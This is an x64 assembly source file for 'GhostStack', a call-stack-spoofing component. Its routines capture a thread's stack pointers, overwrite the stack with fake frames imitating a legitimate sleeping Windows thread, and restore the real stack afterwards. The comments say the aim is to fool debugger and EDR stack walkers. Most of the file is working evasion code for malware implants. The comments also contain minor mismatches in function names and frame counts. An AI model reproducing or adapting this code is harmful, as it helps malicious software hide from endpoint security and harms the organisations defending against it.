# ===========================================================================
# GhostStack -- Call Stack Spoofing (x64 GAS syntax for MinGW/GCC)
# ===========================================================================
#
# This file contains the low-level ASM routines that cannot be done from C:
#   - ghost_asm_capture_context: capture RSP/RBP/RIP into the C context struct
#   - ghost_asm_write_frames:    overwrite stack with synthetic frames
#   - ghost_asm_restore_frames:  restore real stack from backup
#
# These are called by the C helper (ghoststack.c) which handles gadget
# resolution and heap management.
#
# Calling convention: Microsoft x64 ABI
#   RCX = first arg, RDX = second arg, R8 = third, R9 = fourth
#   Shadow space: 32 bytes at [RSP+0] reserved by caller
#   Callee-saved: RBX, RBP, RDI, RSI, R12-R15
#
# ===========================================================================

    .text
    .intel_syntax noprefix

# ---------------------------------------------------------------------------
# void ghost_asm_capture_context(GHOST_STACK_CTX* ctx)
#
# Captures the current thread's RSP, RBP, and return address into the
# context struct. This must be called from a known call depth so we can
# compute the caller's true RSP.
#
# ctx layout (offsets from struct start):
#   +0x28 = real_rsp       (5th field, uintptr_t)
#   +0x30 = real_rbp       (6th field)
#   +0x38 = real_ret_addr  (7th field)
# ---------------------------------------------------------------------------
    .globl ghost_asm_capture_context
ghost_asm_capture_context:
    # RCX = pointer to GHOST_STACK_CTX

    # Our caller's RSP = our current RSP + 8 (the CALL pushed ret addr)
    lea     rax, [rsp + 8]
    mov     [rcx + 0x28], rax       # ctx->real_rsp = caller's RSP

    # Save caller's RBP
    mov     [rcx + 0x30], rbp       # ctx->real_rbp = current RBP

    # Save return address (the address our caller will return to)
    mov     rax, [rsp]              # [RSP] = return address pushed by CALL
    mov     [rcx + 0x38], rax       # ctx->real_ret_addr

    ret

# ---------------------------------------------------------------------------
# void ghost_asm_write_frames(
#     uintptr_t target_rsp,            RCX = stack address to overwrite
#     uintptr_t frame0_ret,            RDX = WaitForSingleObjectEx addr
#     uintptr_t frame1_ret,            R8  = BaseThreadInitThunk addr
#     uintptr_t frame2_ret             R9  = RtlUserThreadStart addr
# )
#
# Writes 4 synthetic stack frames at the target RSP:
#
#   [target + 0x00] = frame0_ret  (WaitForSingleObjectEx)
#   [target + 0x08] = 0           (null RBP -- frame boundary)
#   [target + 0x10] = frame1_ret  (BaseThreadInitThunk)
#   [target + 0x18] = 0
#   [target + 0x20] = frame2_ret  (RtlUserThreadStart)
#   [target + 0x28] = 0
#   [target + 0x30] = 0           (thread root -- NULL terminator)
#   [target + 0x38] = 0
#
# This is the exact pattern a debugger/EDR stack walker expects for a
# legitimate sleeping thread.
# ---------------------------------------------------------------------------
    .globl ghost_asm_write_frames
ghost_asm_write_frames:
    # RCX = target stack address
    # RDX = frame0 (WaitForSingleObjectEx)
    # R8  = frame1 (BaseThreadInitThunk)
    # R9  = frame2 (RtlUserThreadStart)

    # Frame 0
    mov     [rcx + 0x00], rdx       # ret addr: WaitForSingleObjectEx
    xor     rax, rax
    mov     [rcx + 0x08], rax       # null RBP

    # Frame 1
    mov     [rcx + 0x10], r8        # ret addr: BaseThreadInitThunk
    mov     [rcx + 0x18], rax       # null RBP

    # Frame 2
    mov     [rcx + 0x20], r9        # ret addr: RtlUserThreadStart
    mov     [rcx + 0x28], rax       # null RBP

    # Terminator
    mov     [rcx + 0x30], rax       # NULL -- no more frames
    mov     [rcx + 0x38], rax

    ret

# ---------------------------------------------------------------------------
# void ghost_asm_restore_stack(
#     uintptr_t target_rsp,           RCX = stack address to restore to
#     void*     backup_buf,           RDX = source buffer (heap)
#     uint32_t  backup_size           R8D = number of bytes to copy
# )
#
# Copies backup_size bytes from backup_buf to target_rsp.
# This is essentially memcpy but done in ASM to avoid the C runtime
# touching the stack we're restoring (which could corrupt it).
#
# Uses REP MOVSB for simplicity and correctness -- the copy size is
# always a multiple of 8 and < 1024 bytes.
# ---------------------------------------------------------------------------
    .globl ghost_asm_restore_stack
ghost_asm_restore_stack:
    # Save callee-saved registers we clobber
    push    rdi
    push    rsi

    # Set up REP MOVSB: RDI = dest, RSI = src, RCX = count
    mov     rdi, rcx                # dest = target_rsp
    mov     rsi, rdx                # src  = backup_buf
    mov     ecx, r8d                # count = backup_size (32-bit mov zero-extends to RCX)

    # Copy
    cld                             # clear direction flag (forward copy)
    rep     movsb

    # Restore callee-saved
    pop     rsi
    pop     rdi
    ret
